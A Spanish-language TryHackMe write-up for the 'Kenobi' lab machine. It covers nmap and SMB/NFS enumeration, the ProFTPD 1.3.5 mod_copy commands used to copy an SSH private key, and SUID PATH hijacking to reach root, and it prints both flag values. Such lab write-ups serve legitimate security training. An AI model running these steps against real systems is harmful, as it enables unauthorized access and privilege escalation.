---
layout: writeup
title: Kenobi - TryHackMe
excerpt: "Para resolver Kenobi se realizó una enumeración de múltiples servicios como FTP, SMB y NFS, donde se identificó una vulnerabilidad en ProFTPD que permitió obtener una clave privada SSH. A través de un recurso NFS mal configurado se accedió a dicha clave para conseguir acceso inicial. Posteriormente, se escaló privilegios mediante un PATH Hijacking en un binario con permisos SUID, comprometiendo completamente el sistema."
date: 2026-04-05
classes: wide
header:
  teaser: /assets/images/thm-writeup-kenobi/kenobi_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - FTP
  - SMB
  - NFS
  - ProFTPD
  - PATH Hijacking
  - SUID
---

![Logo Máquina Kenobi](/assets/images/thm-writeup-kenobi/kenobi_logo.png)

Para resolver Kenobi se realizó una enumeración de múltiples servicios como FTP, SMB y NFS, donde se identificó una vulnerabilidad en ProFTPD que permitió obtener una clave privada SSH. A través de un recurso NFS mal configurado se accedió a dicha clave para conseguir acceso inicial. Posteriormente, se escaló privilegios mediante un `PATH Hijacking` en un binario con permisos `SUID`, comprometiendo completamente el sistema.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap 1](/assets/images/thm-writeup-kenobi/scanPorts1.png)

![Escaneo puertos Nmap 2](/assets/images/thm-writeup-kenobi/scanPorts2.png)

Como podemos ver, nos ha reportado varios puertos abiertos, los más destacables son: el puerto 21 ***FTP***, el puerto 22 ***SSH***, el puerto 80 servidor ***Apache***, el puerto 111 ***rpcbind*** (es el encargado de mapear todos los puertos con servicios RPC), los puertos 139/445 de ***SMB*** (nos permiten compartir archivos por red) y el puerto 2049 ***NFS*** (permite acceder a directorios y archivos de un servidor a través de la red, tratándolos como si estuvieran en el almacenamiento local).

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, el puerto 21 FTP es un protocolo que permite la transferencia de archivos entre un cliente y un servidor, pero no podemos acceder ya que necesitamos credenciales válidas.

Investigando la versión del servicio ***ProFTPD 1.3.5***, existe una vulnerabilidad que permite copiar archivos en el servidor, mediante el módulo `mod_copy`, ya que nos permite ejecutar los comandos ***SITE CPFR*** y ***SITE CPTO***.

```bash
searchsploit ProFTPD 1.3.5
```

![Vulnerabilidad servidor FTP](/assets/images/thm-writeup-kenobi/vulnerabilidadFTP.png)

Luego, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos dichas credenciales.

Después, está el puerto 80 servidor Apache al que accederemos mediante el navegador. Nos muestra una página que nos dice que no se encuentra disponible, está en mantenimiento.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-kenobi/accesoServerApache.png)

En dicho servidor HTTP solo podemos encontrar en el archivo `/robots.txt` un archivo llamado `admin.html`.

```
http://<IP victima>/robots.txt
```

![Robots servidor Apache](/assets/images/thm-writeup-kenobi/robotsServerApache.png)

Si accedemos a dicho archivo `admin.html`, podemos ver que es una trampa y no nos lleva a ningún lugar.

```
http://<IP victima>/admin.html
```

![Admin Página servidor Apache](/assets/images/thm-writeup-kenobi/adminPaginaApache.png)

Luego, los puertos 139/445 de SMB nos permite enumerar y acceder a recursos compartidos de la máquina víctima. Si accedemos a dichos recursos sin credenciales, podemos encontrar una carpeta llamada `anonymous`.

```bash
smbclient -L //<IP victima>/ -N
```

![SMB Recursos](/assets/images/thm-writeup-kenobi/smbRecursos.png)

Si accedemos a dicha carpeta compartida, podemos ver un archivo llamado `log.txt`. Nos lo podemos descargar para más tarde mirar su contenido. 

```bash
smbclient //<IP victima>/anonymous -N

ls

get log.txt
```

![SMB Descarga Recurso](/assets/images/thm-writeup-kenobi/smbDescargaRecurso.png)

Si accedemos al archivo descargado `log.txt`, podemos ver que se ha configurado una clave privada para el servicio SSH del usuario `kenobi`, en la ruta `/home/kenobi/.ssh/id_rsa`. Además, en dicho log se almacena la configuración del servidor ProFTPD.

```bash
cat log.txt
```

![Archivo Staff](/assets/images/thm-writeup-kenobi/archivoLog.png)

Por último, el puerto 2049 NFS, vamos a obtener más información sobre dicho servidor. Para ello, con la herramienta Nmap podemos lanzar scripts y nos reportará dicha información.

```bash
nmap -p 111 --script=nfs-ls,nfs-showmount,nfs-statfs <IP victima>
```

![Nmap NFS](/assets/images/thm-writeup-kenobi/nmapNFS.png)

Como podemos ver, nos da información del servidor NFS: que directorio podemos montar (`/var`) y el contenido que tiene dicho directorio (`backups`, `cache`, `crash`, `local`, `www`, etc.).

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a explotar dicha vulnerabilidad del servidor ***ProFTPD 1.3.5***. Para ello, obtenemos la clave privada `id_rsa` mediante el módulo `mod_copy`.

```bash
nc <IP victima> 21

SITE CPFR /home/kenobi/.ssh/id_rsa

SITE CPTO /var/tmp/id_rsa
```

![Copia Clave Privada](/assets/images/thm-writeup-kenobi/copiaClavePrivada.png)

Una vez copiado dicha clave al directorio `/var/tmp`, podemos acceder ya que tiene un servidor NFS que está sirviendo dicho directorio. Para ello, vamos a montar `/var` en nuestra máquina.

```bash
mkdir kenobiNFS

sudo mount <IP victima>:/var ./kenobiNFS
```

![Mount NFS](/assets/images/thm-writeup-kenobi/mountNFS.png)

Accedemos a dicho directorio donde se almacena la clave privada (`kenobiNFS/tmp/id_rsa`).

```bash
cd kenobiNFS/tmp/

ls
```

![Clave Privada NFS](/assets/images/thm-writeup-kenobi/clavePrivadaNFS.png)

Copiamos la clave privada y le damos los permisos necesarios para más tarde acceder por SSH.

```bash
cp id_rsa ../../

chmod 600 ../../id_rsa
```

![Copia Clave NFS](/assets/images/thm-writeup-kenobi/copiaClaveNFS.png)

Accedemos con dicha clave privada mediante el servicio SSH.

```bash
ssh -i id_rsa kenobi@<IP victima>
```

![Kenobi SSH](/assets/images/thm-writeup-kenobi/kenobiSSH.png)

Con esto hemos ganado acceso a la máquina víctima con el usuario `kenobi`, y podemos acceder a la flag de usuario que se encuentra en el directorio `kenobi/user.txt`.

```
d0b0f3f53b6caa532a83915e19224899
```

![Flag Usuario](/assets/images/thm-writeup-kenobi/flagUsuario.png)

## Post-explotación

Ahora que tenemos acceso al equipo víctima, solo debemos de elevar nuestros privilegios al usuario `root`, ya que el usuario ***kenobi*** no tiene permisos.

Si analizamos la máquina, podemos ver que dicho usuario `kenobi` tiene permisos SUID en un archivo llamada `/usr/bin/menu`.

```bash
find / -perm -4000 -ls 2>/dev/null
```

![Permisos Menu](/assets/images/thm-writeup-kenobi/permisosMenu.png)

Si lo ejecutamos podemos ver que es una aplicación para mostrar diferente información sobre la máquina: estado del servidor HTTP, versión del kernel y mostrar la configuración de las diferentes interfaces de red.

```bash
menu
```

![Ejecución Menu](/assets/images/thm-writeup-kenobi/ejecucionMenu.png)

Si obtenemos las strings del ejecutable `/usr/bin/menu`, podemos ver que comandos están utilizando para proporcionar dicha información.

```bash
strings /usr/bin/menu
```

![Strings Menu](/assets/images/thm-writeup-kenobi/stringsMenu.png)

Está utilizando comandos sin especificar la ruta absoluta, es decir, se puede ejecutar el comando `curl` pero al no especificar la ruta absoluta, podemos envenenar las rutas `PATH` para que ejecute nuestro ejecutable llamado `curl` en otra ruta. Esta técnica se conoce como `PATH Hijacking`.

Creamos dicho ejecutable con el mismo nombre `/home/kenobi/curl`.

```bash
touch /home/kenobi/curl
```

![Crear Curl](/assets/images/thm-writeup-kenobi/crearCurl.png)

El contenido de dicho archivo será ejecutar una shell Bash.

```bash
vim /home/kenobi/curl
```

![Modificar Curl](/assets/images/thm-writeup-kenobi/modificarCurl.png)

Le damos permisos de ejecución al ejecutable `curl`.

```bash
chmod +x /home/kenobi/curl
```

![Permisos Curl](/assets/images/thm-writeup-kenobi/permisosCurl.png)

Modificamos el `PATH` para que en primer lugar esté nuestro directorio con dicho ejecutable.

```bash
export PATH=/home/kenobi:$PATH
```

![Modificar PATH](/assets/images/thm-writeup-kenobi/modificarPATH.png)

Ejecutamos el archivo `/usr/bin/menu` y elegimos la opción `1`, ya que esto ejecutará nuestro `curl`. Como podemos ver, somos usuarios `root` y tenemos control total sobre la máquina víctima.

```bash
menu

1
```

![Shell Root](/assets/images/thm-writeup-kenobi/shellRoot.png)

Por último, podemos acceder a la flag de root (`177b3cd8562289f37382721c28381f02`) en el directorio `/root/root.txt`.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-kenobi/FlagRoot.png)

## Conclusión

En esta máquina se realizó una enumeración de múltiples servicios como FTP, SMB y NFS, lo que permitió identificar información sensible y una vulnerabilidad en el servidor ProFTPD. Mediante el abuso de dicha vulnerabilidad, se consiguió obtener una clave privada SSH y acceder al sistema. Posteriormente, se identificó un binario con permisos SUID vulnerable a `PATH Hijacking`, lo que permitió escalar privilegios hasta el usuario `root`, comprometiendo completamente la máquina.